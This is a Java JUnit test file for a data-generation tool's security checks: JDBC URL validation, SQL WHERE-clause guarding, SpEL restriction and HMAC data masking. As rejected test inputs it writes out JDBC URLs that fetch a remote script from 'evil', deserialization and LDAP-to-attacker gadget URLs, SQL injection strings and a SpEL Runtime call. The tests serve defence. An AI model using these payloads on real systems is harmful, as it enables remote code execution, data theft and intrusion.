package dev.sdg.core.security;

import dev.sdg.core.generator.DataMasker;
import dev.sdg.core.generator.SpelExpressionEvaluator;
import dev.sdg.core.schema.ColumnDef;
import dev.sdg.core.schema.LogicalType;
import org.junit.jupiter.api.Test;

import java.math.BigDecimal;
import java.time.LocalDate;
import java.util.Locale;

import static org.assertj.core.api.Assertions.*;

class SecurityHardeningTest {

    @Test
    void jdbcSecurityValidatorAllowsLegitimateEnterpriseUrls() {
        assertThatCode(() -> {
            JdbcSecurityValidator.validateJdbcUrl("jdbc:postgresql://sdg-postgres:5432/sdg_core");
            JdbcSecurityValidator.validateJdbcUrl("jdbc:mysql://sdg-mysql:3306/sdg_analytics?useSSL=false");
            JdbcSecurityValidator.validateJdbcUrl("jdbc:sqlserver://sdg-mssql:1433;databaseName=SdgEnterprise;encrypt=true;trustServerCertificate=true");
            JdbcSecurityValidator.validateJdbcUrl("jdbc:db2://sdg-db2:50000/SDGDB");
            JdbcSecurityValidator.validateJdbcUrl("jdbc:oracle:thin:@//oracle-dev:1521/ORCLPDB1");
        }).doesNotThrowAnyException();
    }

    @Test
    void jdbcSecurityValidatorBlocksRceAndSsrfUrls() {
        assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:h2:mem:pwn;INIT=RUNSCRIPT FROM 'http://evil/x.sql'"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:mysql://host:3306/db?autoDeserialize=true&queryInterceptors=com.evil"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:postgresql://host:5432/db?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:mysql://host:3306/db?allowLoadLocalInfile=true"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> JdbcSecurityValidator.validateJdbcUrl("jdbc:oracle:thin:@ldap://attacker/evil"))
                .isInstanceOf(SecurityException.class);
    }

    @Test
    void jdbcSecurityValidatorPreventsSameDatabaseSelfOverwriteAndRedactsSecrets() {
        assertThatThrownBy(() -> JdbcSecurityValidator.assertDistinctSourceAndTarget(
                "jdbc:postgresql://db-qa:5432/appdb?sslmode=require",
                "jdbc:postgresql://db-qa:5432/appdb",
                false
        )).isInstanceOf(SecurityException.class);

        assertThatCode(() -> JdbcSecurityValidator.assertDistinctSourceAndTarget(
                "jdbc:postgresql://db-staging:5432/appdb",
                "jdbc:postgresql://db-qa:5432/appdb",
                false
        )).doesNotThrowAnyException();

        String redacted = JdbcSecurityValidator.redactJdbcUrl("jdbc:mysql://admin:SuperSecret123@host:3306/db?password=AlsoSecret&useSSL=false");
        assertThat(redacted).doesNotContain("SuperSecret123").doesNotContain("AlsoSecret").contains("***");
    }

    @Test
    void sqlSafetyGuardValidatesReadOnlyWhereClauses() {
        assertThat(SqlSafetyGuard.validateReadOnlyWhereClause("STATUS = 'ACTIVE' AND CREATED_AT >= '2026-01-01'"))
                .isEqualTo("STATUS = 'ACTIVE' AND CREATED_AT >= '2026-01-01'");
        // Keywords inside single-quoted string literals must not false-positive
        assertThat(SqlSafetyGuard.validateReadOnlyWhereClause("STATE_NAME = 'DELETE_PENDING'"))
                .isEqualTo("STATE_NAME = 'DELETE_PENDING'");

        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("1=1; DROP TABLE users"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("ID > 0 UNION SELECT password FROM secret"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("ID = 1 -- comment"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("PG_SLEEP(10) = 0"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("STATUS = 'UNCLOSED"))
                .isInstanceOf(SecurityException.class);
        // Dialect-specific bypasses: MySQL backslash quote breakout, Postgres dollar-quoting, subqueries, MySQL # comments
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("STATUS = 'a\\' OR 1=1"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("STATUS = $$ACTIVE$$"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("STATUS = $tag$ACTIVE$tag$"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("ID IN (SELECT id FROM secret_users)"))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> SqlSafetyGuard.validateReadOnlyWhereClause("ID = 1 # mysql comment"))
                .isInstanceOf(SecurityException.class);
        // Doubled single quotes and 'SELECT' inside a literal remain valid
        assertThat(SqlSafetyGuard.validateReadOnlyWhereClause("NAME = 'O''Brien' AND STATUS = 'SELECTED'"))
                .isEqualTo("NAME = 'O''Brien' AND STATUS = 'SELECTED'");
    }

    @Test
    void spelExpressionEvaluatorEnforcesForbiddenConstructsAtCompileTimeAndBoundsCache() {
        SpelExpressionEvaluator eval = new SpelExpressionEvaluator(8);
        assertThatThrownBy(() -> eval.evaluate("T(java.lang.Runtime).getRuntime()", java.util.Map.of()))
                .isInstanceOf(SecurityException.class)
                .hasMessageContaining("Forbidden SpEL");
        assertThatThrownBy(() -> eval.evaluate("new java.lang.String('x')", java.util.Map.of()))
                .isInstanceOf(SecurityException.class);
        assertThatThrownBy(() -> eval.evaluate("1 + " + "1".repeat(5000), java.util.Map.of()))
                .isInstanceOf(SecurityException.class)
                .hasMessageContaining("maximum allowed length");

        for (int i = 0; i < 20; i++) {
            Object val = eval.evaluate(i + " + 1", java.util.Map.of());
            assertThat(val).isEqualTo(i + 1);
        }
        assertThat(eval.cacheSize()).isLessThanOrEqualTo(8);
    }

    @Test
    void hmacDataMaskerSupportsExpandedStrategiesAndKeyIsolation() {
        DataMasker keyA = new DataMasker(42L, Locale.US, "secret-key-A");
        DataMasker keyA2 = new DataMasker(42L, Locale.US, "secret-key-A");
        DataMasker keyB = new DataMasker(42L, Locale.US, "secret-key-B");

        ColumnDef emailCol = new ColumnDef("EMAIL", "VARCHAR(100)", LogicalType.STRING, 100, null, null, true, null, false, false, false);
        ColumnDef dobCol = new ColumnDef("BIRTH_DATE", "DATE", LogicalType.DATE, null, null, null, true, null, false, false, false);
        ColumnDef salaryCol = new ColumnDef("SALARY", "DECIMAL(12,2)", LogicalType.DECIMAL, null, 12, 2, false, null, false, false, false);
        ColumnDef noteCol = new ColumnDef("NOTES", "VARCHAR(100)", LogicalType.STRING, 100, null, null, true, null, false, false, false);

        Object e1 = keyA.maskValue("alice@acmecorp.com", emailCol, DataMasker.MaskStrategy.EMAIL_PRESERVE_DOMAIN);
        Object e2 = keyA2.maskValue("alice@acmecorp.com", emailCol, DataMasker.MaskStrategy.EMAIL_PRESERVE_DOMAIN);
        Object eOtherKey = keyB.maskValue("alice@acmecorp.com", emailCol, DataMasker.MaskStrategy.EMAIL_PRESERVE_DOMAIN);

        assertThat(e1).isEqualTo(e2);
        assertThat(e1).isNotEqualTo(eOtherKey);
        assertThat(String.valueOf(e1)).endsWith("@acmecorp.com").doesNotContain("alice");

        LocalDate origDob = LocalDate.of(1990, 6, 15);
        LocalDate shiftedDob = (LocalDate) keyA.maskValue(origDob, dobCol, DataMasker.MaskStrategy.DATE_SHIFT);
        assertThat(shiftedDob).isNotEqualTo(origDob);
        assertThat(Math.abs(shiftedDob.toEpochDay() - origDob.toEpochDay())).isBetween(1L, 30L);

        BigDecimal origSal = new BigDecimal("100000.00");
        BigDecimal noisySal = (BigDecimal) keyA.maskValue(origSal, salaryCol, DataMasker.MaskStrategy.NUMERIC_NOISE);
        assertThat(noisySal).isNotEqualTo(origSal);
        assertThat(noisySal.doubleValue()).isBetween(85_000.0, 115_000.0);

        assertThat(keyA.maskValue("sensitive bio", noteCol, DataMasker.MaskStrategy.NULLIFY)).isNull();
        assertThat(keyA.maskValue("sensitive bio", noteCol, DataMasker.MaskStrategy.CONSTANT)).isEqualTo("REDACTED");
    }
}
